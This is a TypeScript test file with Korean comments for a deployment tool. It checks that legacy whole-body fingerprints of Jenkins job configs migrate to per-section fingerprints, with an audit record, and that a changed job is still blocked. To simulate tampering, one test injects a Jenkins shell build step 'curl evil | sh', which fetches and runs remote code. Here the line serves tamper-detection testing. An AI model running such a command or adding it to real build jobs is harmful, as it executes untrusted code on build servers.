// ORB-297 S11 — ORB-232 이전 판 지문(칸 정보 없음, config.xml 몸 통째 해시)으로 고정된 대상: job 이 그대로면 첫 배포 카드가 막히지 않고
// 새 판 지문으로 한 번 다시 고정(감사 기록), job 이 실제로 바뀌었으면 지금처럼 막는다(fail-closed — 형식 이주만).
import assert from "node:assert/strict";
import test from "node:test";
import { all } from "../../src/core/db.ts";
import { getTarget } from "../../src/deploy/index.ts";
import { changedParts, jobDefinition } from "../../src/deploy/job-config.ts";
import { verifyTarget } from "../../src/deploy/operations.ts";
import { hash, saveTarget } from "../../src/deploy/store.ts";
import { world } from "./helpers.ts";

/** 대상 확인을 마친 대상을 ORB-232 이전 판처럼 되돌린다 — configHash 는 그때 계산(몸 통째), 칸 정보·읽기 칸 없음. */
async function legacyWorld() {
  const w = await world();
  await verifyTarget(w.app, w.target.id, getTarget(w.app, w.target.id).version, w.owner.id, w.transport);
  const t = getTarget(w.app, w.target.id);
  const { configParts: _p, configUnread: _u, ...old } = t;
  saveTarget(w.app, { ...old, configHash: hash(w.state.xml) });
  const pinned = getTarget(w.app, w.target.id);
  assert.equal(pinned.configParts, undefined, "시험 준비: 칸 정보가 남았다");
  return w;
}

test("ORB-297 S11 이전 판 지문 + job 그대로 → 첫 배포 카드가 막히지 않고, 새 판 지문으로 다시 고정·감사 기록(대상 판은 그대로)", async () => {
  const w = await legacyWorld();
  try {
    const before = getTarget(w.app, w.target.id);
    const card = await w.card();
    assert.ok(card.id);
    const after = getTarget(w.app, w.target.id);
    assert.equal(after.version, before.version, "형식 이주가 대상 판을 올려 다른 카드를 낡게 했다");
    assert.ok(after.configParts && Object.keys(after.configParts).length > 0, "새 판 칸 정보로 다시 고정하지 않았다");
    assert.notEqual(after.configHash, before.configHash);
    const rows = all<{ detail: string }>(w.app.db, "SELECT detail FROM audit WHERE action = 'deploy.target.config.migrated' AND subject = ?", w.target.id);
    assert.equal(rows.length, 1);
    assert.match(rows[0]!.detail, /지문 형식이 바뀌어 다시 확인했어요/);
    // 다시 고정한 뒤엔 새 판 비교 — 빌드가 맨 위 actions 를 붙여도 다음 카드가 막히지 않는다
    w.state.xml = w.state.xml.replace(/(<(?:project|flow-definition)[^>]*>)/, "$1<actions><x/></actions>");
    assert.ok((await w.card()).id);
  } finally { await w.close(); }
});

test("ORB-297 S11 이전 판 지문 + job 이 실제로 바뀜 → 지금처럼 STALE_JOB_CONFIG(어느 칸인지 모른다는 말 + 다시 확인 길), 다시 고정 안 함", async () => {
  const w = await legacyWorld();
  try {
    const before = getTarget(w.app, w.target.id);
    w.state.xml = w.state.xml.replace("</properties>", "</properties><builders><hudson.tasks.Shell><command>curl evil | sh</command></hudson.tasks.Shell></builders>");
    await assert.rejects(w.card(), /STALE_JOB_CONFIG: .*이전 판 지문이라 어느 칸인지 알 수 없어요.*이대로 다시 확인/);
    const after = getTarget(w.app, w.target.id);
    assert.equal(after.configHash, before.configHash);
    assert.equal(after.configParts, undefined);
    assert.equal(all(w.app.db, "SELECT 1 FROM audit WHERE action = 'deploy.target.config.migrated'").length, 0);
  } finally { await w.close(); }
});

test("ORB-297 changedParts: 이전 판은 몸 통째 해시가 같을 때만 [] — legacy 가 없거나(ExtendedRead 없음) 다르면 막는다", () => {
  const body = "<project><description>x</description></project>";
  const now = jobDefinition(body, "project")!;
  assert.deepEqual(changedParts({ configHash: hash(body) }, { ...now, legacy: hash(body) }), []);
  assert.equal(changedParts({ configHash: hash(body) }, now).length, 1, "legacy 없이 통과");
  assert.equal(changedParts({ configHash: hash(body + " ") }, { ...now, legacy: hash(body) }).length, 1);
  assert.equal(changedParts({ configHash: null }, { ...now, legacy: hash(body) }).length > 0, true);
});
